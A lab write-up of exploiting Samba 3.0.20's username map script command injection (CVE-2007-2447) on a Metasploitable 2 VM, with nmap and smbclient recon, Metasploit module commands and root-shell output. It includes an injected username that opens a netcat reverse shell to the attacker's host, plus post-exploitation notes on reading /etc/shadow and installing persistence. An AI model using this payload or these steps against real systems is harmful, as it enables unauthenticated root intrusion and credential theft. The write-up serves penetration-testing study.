# Metasploitable 2 — Writeup #3 (Samba usermap_script)

**Target:** 192.168.56.141
**Date:** 2026-10-17
**Attacker:** Parrot OS 7.4
**Attack Vector:** CVE-2007-2447 — Samba 3.0.20 "username map script" Command Execution

---

## Summary

Exploited a command injection vulnerability in Samba 3.0.20 via the non-default `username map script` option. Sent a malicious SMB username containing shell metacharacters (backticks) to execute arbitrary commands as root, without authentication.

**Privilege level achieved:** root
**Vulnerability class:** Command Injection (CWE-78)
**CVE:** CVE-2007-2447

---

## What Is Samba?

Samba is Linux's implementation of the SMB (Server Message Block) protocol — the same protocol Windows uses for file and printer sharing. It runs on ports 139 and 445.

Metasploitable 2 runs an old version: **Samba 3.0.20** (from Debian, circa 2008).

---

## Reconnaissance

### Full port scan
```bash
sudo nmap -sC -sV -Pn -p- -T4 192.168.56.141
```

Key findings:
```text

139/tcp  open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
445/tcp  open  netbios-ssn Samba smbd 3.0.20-Debian (workgroup: WORKGROUP)

SMB Enumeration
bash

smbclient -L //192.168.56.141/ -N

Result:
text

Anonymous login successful

        Sharename       Type      Comment
        ---------       ----      -------
        print$          Disk      Printer Drivers
        tmp             Disk      oh noes!
        opt             Disk
        IPC$            IPC       IPC Service (metasploitable server (Samba 3.0.20-Debian))
        ADMIN$          IPC       IPC Service (metasploitable server (Samba 3.0.20-Debian))

    Anonymous access is enabled

    tmp share is writable

    opt share requires authentication

Vulnerability Analysis
CVE-2007-2447 — Samba "username map script" Command Execution

What it is:
Samba 3.0.20 through 3.0.25rc3 has a non-default configuration option called username map script. When enabled, Samba runs an external shell script to map Windows usernames to Linux usernames. The username is passed to the shell without sanitization.

How the injection works:

    Attacker sends an SMB username like: /=nohup <command>``

    Samba passes this to /bin/sh as part of a command

    Backticks (`) execute the enclosed command

    The command runs as root because the Samba daemon runs as root

Why it's critical:

    No authentication required — the option is used before authentication

    Runs as root — the Samba daemon has root privileges

    Trivial to exploit — one username triggers it

Exploitation
Method 1: Manual (Attempted, Failed)

Attempted manual exploitation via smbclient:
bash

smbclient //192.168.56.141/tmp -U '/=`nohup nc 192.168.56.1 4444 -e /bin/sh`%password' -c 'ls'

Result:
text

session setup failed: NT_STATUS_LOGON_FAILURE

Why it failed: Modern smbclient (version 4.x) sanitizes usernames and does not pass the malicious input as-is. The vulnerable Samba server only receives a sanitized version.

Lesson learned: Manual exploitation requires crafting raw SMB packets (e.g., with impacket or a custom SMB client). This is why most public PoCs for CVE-2007-2447 use Metasploit's custom SMB implementation.
Method 2: Metasploit (Successful)
bash

msfconsole -q
use exploit/multi/samba/usermap_script
set RHOSTS 192.168.56.141
set LHOST 192.168.56.1
set LPORT 4444
run

Result:
text

[*] Started reverse TCP handler on 192.168.56.1:4444
[*] Command shell session 1 opened (192.168.56.1:4444 -> 192.168.56.141:44100)

Confirmed root:
text

id → uid=0(root) gid=0(root) groups=0(root)

Post-Exploitation

    Full root shell access

    Can read /etc/shadow, /root/*

    Can modify any file, install persistence, pivot

Lessons Learned

    Samba is a huge attack surface — always enumerate it (shares, users, version)

    Command injection via unsanitized input is a classic vulnerability class

    Not every CVE has a working manual PoC — some are only practical via Metasploit

    Modern tools may sanitize input that older vulnerable services don't

    Anonymous SMB access is a common misconfiguration in real engagements

    Service version detection (from Nmap) turned directly into this exploit

Timeline

    20:04 — Full port scan revealed Samba 3.0.20

    20:11 — smbclient enumeration found shares

    01:05 — Manual exploit attempted, failed

    01:08 — Metasploit exploit succeeded, root obtained

Evidence

    Scan output: scans/full-detail.*

    Session transcript captured above
